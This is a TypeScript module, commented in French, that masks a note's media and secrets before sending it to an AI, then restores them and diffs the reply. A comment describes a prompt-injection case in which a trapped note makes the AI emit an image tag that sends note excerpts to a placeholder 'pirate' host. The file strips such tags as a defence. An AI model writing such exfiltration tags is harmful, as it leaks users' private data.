/**
 * Ce que l'IA voit de la note, et comment sa réponse revient sans rien abîmer.
 *
 * Images, dessins, vidéos, pièces jointes et liens vers des notes ne sont JAMAIS envoyés tels quels :
 * ils deviennent des marqueurs numérotés [img:3], [obj:1], [video:2], [pj:4], [lien:5]. Un passage flouté aussi
 * ([secret:6]) : l'IA sait qu'il y a quelque chose, jamais quoi.
 * Au retour, chaque marqueur est remplacé par l'objet d'origine, intact.
 * Pour « toute la note », la réponse est comparée bloc par bloc : seuls les passages cochés changent,
 * et un objet que l'IA aurait oublié est remis à sa place (par défaut).
 */
import { generateHTML, generateJSON, type JSONContent, type Extensions } from '@tiptap/core'
import { schemaExtensions } from '../editor/schema'
import { isSecret } from '../secret/mask'

/** passage flouté : un objet comme un autre, dont l'IA ne voit que le numéro ; `content` garde le vrai texte */
const HIDDEN = 'passageFloute'
const BLOCK_OBJ: Record<string, string> = { image: 'img', imageRow: 'img', drawing: 'obj', video: 'video', youtube: 'video', rawHtml: 'obj', sommaire: 'obj' }
const INLINE_OBJ: Record<string, string> = { pdfAttachment: 'pj', noteLink: 'lien', [HIDDEN]: 'secret' }
export const MK_RE = /\[(?:img|obj|video|pj|lien|secret):(\d+)\]/g
const SPLIT_RE = /(\[(?:img|obj|video|pj|lien|secret):\d+\])/
const HAS_MK = /\[(?:img|obj|video|pj|lien|secret):\d+\]/
const ONE_RE = /^\[(?:img|obj|video|pj|lien|secret):(\d+)\]$/

let ext: Extensions | null = null
export const extensions = () => (ext ??= schemaExtensions())

export interface Objs { list: JSONContent[] }

const clone = <T>(x: T): T => JSON.parse(JSON.stringify(x))

/** Remplace les objets par des marqueurs (copie ; l'original n'est pas touché). */
export function slimNodes(content: JSONContent[] | undefined, objs: Objs): JSONContent[] {
  const out: JSONContent[] = []
  let last: JSONContent | null = null
  for (const n of content ?? []) {
    if (isSecret(n)) {
      if (last) { last.content!.push(n); continue }
      last = { type: HIDDEN, content: [n] }
      objs.list.push(last)
      out.push({ type: 'text', text: `[secret:${objs.list.length}]` })
      continue
    }
    last = null
    const bk = n.type && BLOCK_OBJ[n.type]
    const ik = n.type && INLINE_OBJ[n.type]
    if (bk) { objs.list.push(n); out.push({ type: 'paragraph', content: [{ type: 'text', text: `[${bk}:${objs.list.length}]` }] }); continue }
    if (ik) { objs.list.push(n); out.push({ type: 'text', text: `[${ik}:${objs.list.length}]` }); continue }
    const c: JSONContent = { ...n }
    if (n.content) c.content = slimNodes(n.content, objs)
    out.push(c)
  }
  return out
}

/** HTML compact envoyé à l'IA. */
export function toHtml(content: JSONContent[]): string {
  if (!content.length) return ''
  return generateHTML({ type: 'doc', content }, extensions()).replace(/ style="[^"]*"/g, '').replace(/\s+/g, ' ').trim()
}

/** Légende des marqueurs (ce qu'est chaque objet), pour que l'IA puisse en parler. */
export function legend(objs: Objs): string {
  return objs.list.map((n, i) => {
    const k = (n.type && (BLOCK_OBJ[n.type] || INLINE_OBJ[n.type])) || 'obj'
    const a = n.attrs ?? {}
    const what = n.type === HIDDEN ? 'donnée confidentielle masquée' : n.type === 'drawing' ? 'dessin / schéma' : n.type === 'sommaire' ? 'sommaire automatique de la note' : n.type === 'image' || n.type === 'imageRow' ? 'image' : n.type === 'pdfAttachment' ? 'fichier joint' : n.type === 'noteLink' ? 'lien vers la note' : n.type === 'youtube' || n.type === 'video' ? 'vidéo' : 'objet'
    const label = a.caption || a.title || a.name || (a.alt && !/^(dessin|image)$/i.test(a.alt) ? a.alt : '') || ''
    return `[${k}:${i + 1}] = ${what}${label ? ` « ${String(label).slice(0, 80)} »` : ''}`
  }).join('\n')
}

// ------------------------------------------------------------------ retour

/**
 * Analyse la réponse de l'IA (HTML, ou texte simple) en blocs de la note, marqueurs encore en texte.
 * `stats.dropped` : nombre de médias écrits par l'IA et retirés (à signaler dans le panneau, pas dans la note).
 */
export function parseAnswer(raw: string, stats?: { dropped: number }): JSONContent[] {
  let t = String(raw || '').trim().replace(/^```(?:html)?\s*\n?/i, '').replace(/\n?```\s*$/, '').trim()
  if (!/<(p|h[1-6]|ul|ol|table|pre|div|blockquote)\b/i.test(t)) t = mdLite(t)
  // audit 0.3.8 bis (M3) : les balises de média sont retirées avant l'analyse, pour qu'une image au milieu d'une
  // phrase ne la coupe pas en trois paragraphes (dropMedia reste le filet de sécurité, sur les nœuds)
  if (/<(img|picture|video|audio|iframe|object|embed|svg)\b/i.test(t) && typeof DOMParser !== 'undefined') {
    const body = new DOMParser().parseFromString(`<body>${t}</body>`, 'text/html').body
    for (const el of body.querySelectorAll('img,picture,video,audio,iframe,object,embed,svg')) {
      if (el.parentElement?.closest('img,picture,video,audio,iframe,object,embed,svg')) continue
      el.remove(); if (stats) stats.dropped++
    }
    t = body.innerHTML
  }
  const doc = generateJSON(t, extensions())
  return dropMedia(doc.content ?? [], stats).filter((n: JSONContent) => !(n.type === 'paragraph' && !n.content?.length))
}

/**
 * Avertissement du panneau quand des médias écrits par l'IA ont été retirés. audit 0.3.8 bis (M3) : il n'est
 * plus mis à la place du média dans la réponse (« Insérer » le collait dans la note).
 */
export const mediaDropped = (n: number) => n > 1 ? `🚫 ${n} images ou médias extérieurs retirés de la réponse (protection de tes notes)` : '🚫 1 image ou média extérieur retiré de la réponse (protection de tes notes)'
/** audit 0.3.8 : nœuds qui chargent ou portent une adresse (image, dessin, vidéo, HTML brut, pièce jointe). */
const MEDIA_NODES = new Set([...Object.keys(BLOCK_OBJ), ...Object.keys(INLINE_OBJ).filter((k) => k !== 'noteLink')])

/**
 * audit 0.3.8 : une réponse de l'IA ne garde AUCUN média qu'elle aurait écrit elle-même. Une note piégée
 * (page clippée, document importé) peut lui faire écrire `<img src="https://pirate/?q=extraits des notes">` :
 * l'image serait demandée dès l'affichage, sans clic. Seuls les marqueurs [img:N]… (objets de la note,
 * remis par `restore`) donnent des médias. Les liens cliquables (marque link) restent.
 */
export function dropMedia(content: JSONContent[], stats?: { dropped: number }): JSONContent[] {
  const out: JSONContent[] = []
  for (const n of content) {
    if (n.type && MEDIA_NODES.has(n.type)) { if (stats) stats.dropped++; continue }
    out.push(n.content ? { ...n, content: dropMedia(n.content, stats) } : n)
  }
  return out
}

const escH = (s: string) => s.replace(/[&<>]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;' })[c]!)
/** l'IA a répondu en texte / Markdown malgré la consigne : conversion simple */
function mdLite(t: string): string {
  const out: string[] = []
  const inl = (s: string) => escH(s).replace(/\*\*([^*]+)\*\*/g, '<b>$1</b>').replace(/`([^`]+)`/g, '<code>$1</code>')
  for (const block of t.split(/\n{2,}/)) {
    const ls = block.split('\n')
    const h = /^(#{1,4})\s+(.*)$/.exec(ls[0])
    if (h && ls.length === 1) { out.push(`<h${h[1].length}>${inl(h[2])}</h${h[1].length}>`); continue }
    if (/^```/.test(ls[0])) { out.push(`<pre><code>${escH(ls.slice(1).filter((l) => !/^```/.test(l)).join('\n'))}</code></pre>`); continue }
    if (ls.every((l) => /^\s*[-*•]\s+/.test(l))) { out.push('<ul>' + ls.map((l) => `<li><p>${inl(l.replace(/^\s*[-*•]\s+/, ''))}</p></li>`).join('') + '</ul>'); continue }
    if (ls.every((l) => /^\s*\d+[.)]\s+/.test(l))) { out.push('<ol>' + ls.map((l) => `<li><p>${inl(l.replace(/^\s*\d+[.)]\s+/, ''))}</p></li>`).join('') + '</ol>'); continue }
    out.push(`<p>${ls.map(inl).join('<br>')}</p>`)
  }
  return out.join('')
}

const isInlineObj = (n: JSONContent) => !!(n.type && INLINE_OBJ[n.type])
const realNodes = (o: JSONContent): JSONContent[] => (o.type === HIDDEN ? clone(o.content!) : [clone(o)])
/** un objet oublié par l'IA, prêt à être remis seul dans la note */
export const standalone = (o: JSONContent): JSONContent => (isInlineObj(o) ? { type: 'paragraph', content: realNodes(o) } : o)
const CAN_HOLD_BLOCKS = new Set(['doc', 'listItem', 'taskItem', 'tableCell', 'tableHeader', 'blockquote', 'callout', 'foldBlock'])

/**
 * Remet les objets à la place de leurs marqueurs. Un marqueur d'image seul dans un paragraphe
 * redevient l'image ; au milieu d'une phrase, le paragraphe est coupé autour.
 * `used` reçoit les numéros retrouvés.
 */
export function restore(content: JSONContent[], objs: Objs, used: Set<number>, parent = 'doc'): JSONContent[] {
  const out: JSONContent[] = []
  for (const n of content) {
    const hasText = n.content?.some((c) => c.type === 'text')
    if (!hasText || !n.content!.some((c) => c.type === 'text' && HAS_MK.test(c.text || ''))) {
      out.push(n.content && !hasText ? { ...n, content: restore(n.content, objs, used, n.type) } : n)
      continue
    }
    // bloc de texte contenant des marqueurs
    let cur: JSONContent[] = []
    const flush = () => { if (cur.length) out.push({ ...n, content: cur }); cur = [] }
    for (const c of n.content!) {
      if (c.type !== 'text') { cur.push(c); continue }
      for (const part of (c.text || '').split(SPLIT_RE)) {
        if (!part) continue
        const m = ONE_RE.exec(part)
        const o = m && objs.list[+m[1] - 1]
        if (!o) { cur.push({ ...c, text: part }); continue }
        used.add(+m![1])
        if (isInlineObj(o)) { cur.push(...realNodes(o)); continue }
        if (!CAN_HOLD_BLOCKS.has(parent) || n.type === 'codeBlock') { cur.push({ ...c, text: part }); continue } // impossible ici : laissé en texte
        // les espaces autour du marqueur ne valent pas un paragraphe
        while (cur.length && cur[cur.length - 1].type === 'text' && !cur[cur.length - 1].text!.trim()) cur.pop()
        flush()
        out.push(clone(o))
      }
    }
    if (cur.some((x) => x.type !== 'text' || x.text!.trim())) flush()
  }
  return out
}

/** Numéros des objets présents dans des blocs (forme avec marqueurs). */
export function markersIn(content: JSONContent[]): Set<number> {
  const s = new Set<number>()
  const walk = (n: JSONContent) => { if (n.type === 'text') for (const m of (n.text || '').matchAll(MK_RE)) s.add(+m[1]); n.content?.forEach(walk) }
  content.forEach(walk)
  return s
}

// ------------------------------------------------------------------ comparaison bloc par bloc

const plain = (n: JSONContent): string => n.type === 'text' ? n.text || '' : (n.content ?? []).map(plain).join(' ')
const isBlank = (n: JSONContent) => !plain(n).replace(/[\s\u200b]+/g, '') && n.type !== 'horizontalRule' && n.type !== 'table'
const keyOf = (n: JSONContent) => {
  const t = plain(n).replace(/[\s\u200b]+/g, ' ').trim()
  return (/^(\[(?:img|obj|video|pj|lien|secret):\d+\] ?)+$/.test(t) ? '' : n.type) + '|' + t
}

export interface Hunk {
  /** index (dans la note) des blocs remplacés ou supprimés */
  old: number[]
  /** nouveaux blocs (objets déjà remis) */
  nw: JSONContent[]
  /** blocs de la réponse, avec leurs marqueurs (pour l'aperçu) */
  nwSlim: JSONContent[]
  /** l'ajout se place avant ce bloc (index dans la note), ou à la fin si -1 */
  before: number
  /** objets des anciens blocs que la réponse a oubliés */
  lost: JSONContent[]
  on: boolean
}

/**
 * Compare la note (blocs avec marqueurs) à la réponse (blocs avec marqueurs) : plus longue suite commune
 * sur le texte, puis paquets de changements.
 */
export function diff(oldSlim: JSONContent[], answer: JSONContent[], objs: Objs, cut = false): Hunk[] {
  const oi = oldSlim.map((_, i) => i).filter((i) => !isBlank(oldSlim[i]))
  const ok = oi.map((i) => keyOf(oldSlim[i]))
  const nk = answer.map(keyOf)
  const A = ok.length, B = nk.length
  const L = Array.from({ length: A + 1 }, () => new Uint16Array(B + 1))
  for (let i = A - 1; i >= 0; i--) for (let j = B - 1; j >= 0; j--) L[i][j] = ok[i] === nk[j] ? L[i + 1][j + 1] + 1 : Math.max(L[i + 1][j], L[i][j + 1])
  const raw: { old: number[]; nw: JSONContent[]; before: number }[] = []
  let cur: { old: number[]; nw: JSONContent[]; before: number } | null = null
  let i = 0, j = 0
  const close = (before: number) => { if (cur) { cur.before = before; raw.push(cur); cur = null } }
  while (i < A || j < B) {
    if (i < A && j < B && ok[i] === nk[j]) { close(oi[i]); i++; j++; continue }
    cur ??= { old: [], nw: [], before: -1 }
    if (j < B && (i >= A || L[i][j + 1] >= L[i + 1][j])) cur.nw.push(answer[j++])
    else cur.old.push(oi[i++])
  }
  close(-1)
  const usedAll = markersIn(answer)
  return raw.map((r, k) => {
    const lostIdx = [...markersIn(r.old.map((x) => oldSlim[x]))].filter((n) => !usedAll.has(n))
    const used = new Set<number>()
    const nw = restore(r.nw, objs, used)
    // note trop longue (coupée) : les suppressions de la fin ne sont pas de vraies suppressions
    const on = !(cut && !r.nw.length && !raw.slice(k + 1).some((x) => x.nw.length))
    return { old: r.old, nw, nwSlim: r.nw, before: r.old.length ? r.old[0] : r.before, lost: lostIdx.map((n) => clone(objs.list[n - 1])), on }
  })
}

/** Nouvelle liste de blocs de la note, avec les changements cochés. */
export function applyHunks(oldDoc: JSONContent[], hunks: Hunk[], keepLost: boolean): JSONContent[] {
  const chosen = hunks.filter((h) => h.on)
  const skip = new Set(chosen.flatMap((h) => h.old))
  const at = new Map<number, JSONContent[]>()
  for (const h of chosen) {
    const add = [...h.nw, ...(keepLost ? h.lost.map(standalone) : [])]
    const k = h.before
    at.set(k, [...(at.get(k) ?? []), ...add])
  }
  const out: JSONContent[] = []
  oldDoc.forEach((n, i) => { out.push(...(at.get(i) ?? [])); if (!skip.has(i)) out.push(n) })
  out.push(...(at.get(-1) ?? []))
  return out.length ? out : [{ type: 'paragraph' }]
}

/** Aperçu lisible (marqueurs → pastilles), pour le panneau. */
export function previewHtml(content: JSONContent[], objs: Objs): string {
  const html = toHtml(content)
  return html.replace(MK_RE, (m, n) => {
    const o = objs.list[+n - 1]
    const icon = !o ? '❔' : o.type === 'drawing' ? '✏️' : o.type === 'sommaire' ? '📑' : o.type === HIDDEN ? '🔒' : o.type === 'noteLink' ? '📝' : o.type === 'pdfAttachment' ? '📎' : o.type === 'video' || o.type === 'youtube' ? '🎬' : '🖼'
    return `<span class="ai-chip">${icon} ${m.slice(1, -1)}</span>`
  })
}
